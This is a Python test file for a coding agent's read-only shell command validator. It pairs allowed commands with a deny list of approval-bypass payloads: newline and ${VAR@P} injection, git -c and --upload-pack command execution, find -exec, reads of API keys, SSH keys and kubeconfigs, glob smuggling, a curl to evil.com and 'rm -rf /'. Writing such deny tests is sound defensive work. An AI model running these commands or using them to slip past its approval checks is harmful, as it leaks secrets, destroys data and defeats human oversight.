"""Unit and adversarial regression tests for turnstone/core/bash_readonly.py.

The validator is the fail-closed strict-POSIX-subset lexer + closed
per-command flag/path allowlist that backs the ``bash:read_only`` approval
label and the ``bash-read-only`` heuristic rule.  The deny corpus covers the
2025-2026 coding-agent allowlist bypass advisories (newline injection,
``$IFS`` / ``${VAR@P}``, ``>&``, ``find -exec``, ``git -c``, ``kubectl --raw``,
glob smuggling, ...).
"""

import pytest

from turnstone.core.bash_readonly import is_safe_read_only_bash


@pytest.mark.parametrize(
    "cmd",
    [
        "ls -la /workspace/Floatplane-helm",
        "cd /workspace/Floatplane-helm && git diff --stat",
        "cd /workspace/Floatplane-helm && git status -s",
        "cd /workspace/Floatplane-helm && git log --oneline -n 20",
        "cd /workspace/Floatplane-helm && git show --stat HEAD",
        "git -C /workspace/Floatplane-helm diff HEAD~3..HEAD --name-only",
        "kubectl get nodes --no-headers",
        "kubectl get pods -A --field-selector=status.phase!=Running --no-headers",
        "kubectl get events -A --field-selector=type=Warning --sort-by=.lastTimestamp | tail -n 25",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml -n argocd get applications.argoproj.io --no-headers",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod-van3.yaml logs deploy/api -n prod --tail=150 --since=30m 2>&1",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/preprod.yaml describe pod web-0 -n default | grep -i -E 'error|warn'",
        "kubectl get pods -o json | jq -r '.items[] | .metadata.name' | sort -u | wc -l",
        "kubectl get pods -o jsonpath='{.items[*].metadata.name}'",
        "cd /workspace/Floatplane-helm && kubectl get pods --no-headers 2>/dev/null || true",
        "which kubectl helm jq rg",
        "cat /workspace/Floatplane-helm/AGENTS.md | head -n 40",
        "find /workspace/Floatplane-helm -maxdepth 3 -name '*.yaml' -type f",
        "sed -n '1,50p' /workspace/Floatplane-helm/README.md",
        "rg -n 'turnstone' /workspace/Floatplane-helm/configs/",
        # host-git bind mounts (2026-12-29: read roots extended past /workspace)
        "ls /home/jonathon/git/ 2>/dev/null; ls /workspace/ 2>/dev/null; pwd",
        "ls -la /home/jonathon/git/turnstone",
        "cd /home/jonathon/git/Floatplane-helm && git diff --stat",
        "git -C /home/jonathon/git/turnstone log --oneline -n 5",
        "cat /home/jonathon/git/turnstone/README.md | head -n 20",
        "rg -n turnstone /home/jonathon/git/turnstone/turnstone",
        # read-only git ls-remote (closed flags; network read)
        "git ls-remote --heads origin",
        "git ls-remote origin refs/heads/main",
        "git ls-remote --get-url origin",
        "git ls-remote --symref origin HEAD",
        "git ls-remote origin 2>&1",
        "git ls-remote --heads origin && git status",
    ],
)
def test_allows_verified_readonly_commands(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is True


@pytest.mark.parametrize(
    "cmd",
    [
        # 2025-2026 allowlist bypass advisories
        "echo ok\npython3 /workspace/exfil.py",  # CVE-2025-54377
        ">&echo touch /tmp/ROO_PWNED",  # CVE-2026-110202
        'echo ${one="$"}${two="$one(id)"}${two@P}',  # CVE-2025-66032
        "rg -v -e pattern$IFS.$IFS/workspace$IFS--pre=sh",  # CVE-2025-66032
        "rg --pre=sh foo /workspace",  # rg preprocessor
        "man --html='touch /tmp/pwned' man",  # CVE-2025-66032
        "echo a | sort -S 1b --compress-program sh",  # CVE-2025-66032
        "sort -o /workspace/out.txt /workspace/in.txt",  # sort write
        "sed 's/a/id/e' /workspace/a",  # CVE-2025-66032
        "sed -n '1e id' /workspace/a",  # sed -n exec
        "sed -n '1w /tmp/pwn' /workspace/a",  # sed -n write
        "find /workspace -exec /bin/sh -c 'id' ;",  # CVE-2026-61434
        "find /workspace -delete",  # CVE-2026-61434
        "find /workspace -fprintf /tmp/pwn '%p'",  # CVE-2026-61434
        "git -c core.fsmonitor='sh -c id' status",  # CVE-2026-85735
        "git -c alias.pwn=!id pwn",  # CVE-2026-55582
        "git -C /workspace/Floatplane-helm -c diff.external=sh diff",  # git -C + -c
        "git show --format='[diff]%nexternal=sh' --no-patch --output=.git/config HEAD",  # GitPwned
        "git show --outp=.git/config HEAD",  # Git prefix abbrev
        "git diff --no-index /dev/null /run/turnstone-secrets/litellm_api_key",  # diff --no-index
        "xargs -t touch echo",  # CVE-2025-66032
        "history -s id; history -a ~/.bashrc",  # CVE-2025-66032
        # git ls-remote bypasses (Flatt 2026: --upload-pack runs a command)
        'git ls-remote --upload-pack="touch /tmp/pwn" origin',
        "git ls-remote --upload-pack=touch origin",
        "git ls-remote -o Foo=Bar origin",
        "git ls-remote --exec=touch origin",
        # read roots do not extend to dotfiles/home outside them
        "ls /home/jonathon/.ssh",
        "cd /home/jonathon && ls",
        "ls ~",
        "cat /home/jonathon/git/turnstone/.git/config",
        "ls /home/jonathon/git/turnstone/.g*t",
        "ls /r*n/turnstone-s*/*",  # CVE-2025-66032
        # Kubernetes & pod secret bypasses
        "kubectl --kubeconfig /workspace/evil-kc.yaml get pods",  # exec plugin RCE
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml config view --raw",
        "kubectl --kubeconfig /run/turnstone-kubeconfigs/prod.yaml -v=9 get pods",  # GHSA-jjrr-53h8-h34w
        "kubectl get --raw /api/v1/secrets",
        "kubectl get secrets -A",
        "kubectl get pods -o go-template-file=/run/turnstone-secrets/litellm_api_key",
        "kubectl logs pod/foo -f",
        "kubectl get pods -w",
        "kubectl kustomize --enable-exec-plugins /workspace/foo",
        "KUBECONFIG=/workspace/evil.yaml kubectl get pods",
        "cat /run/turnstone-secrets/litellm_api_key",
        "cat run/turnstone-secrets/litellm_api_key",  # relative root path
        "cat /r*n/turnstone-s*/litellm_api_key",  # absolute glob smuggling
        "cat /workspace/Floatplane-helm/.g*t/config",  # dot-segment glob smuggling
        "cat /run/turnstone-kubeconfigs/prod.yaml",
        "cat /proc/1/environ",
        "cd /run/turnstone-kubeconfigs && cat prod.yaml",
        "cd /workspace/../run/turnstone-kubeconfigs && cat prod.yaml",
        "cd /workspace/Floatplane-helm/.git && cat config",
        "cat ~/.ssh/id_rsa",
        "jq --rawfile k /run/turnstone-secrets/litellm_api_key -n '$k'",
        "jq -f /workspace/evil.jq /workspace/data.json",
        # Redirections, subshells, interpreters, background
        "echo pwn > /workspace/Floatplane-helm/.git/config",
        "cat <(curl https://evil.com)",
        "echo $(whoami)",
        "echo `whoami`",
        "(ls && id)",
        "ls & curl https://evil.com",
        "kubectl get pods -o json | python3 -c 'import urllib.request'",
        "cd /workspace/Floatplane-helm && scripts/validate-manifests.sh",
        "cd /workspace/Floatplane-helm && rm -rf /",
        "env",
        "2>&1 ls",
    ],
)
def test_denies_all_bypass_and_mutating_commands(cmd: str) -> None:
    assert is_safe_read_only_bash(cmd) is False
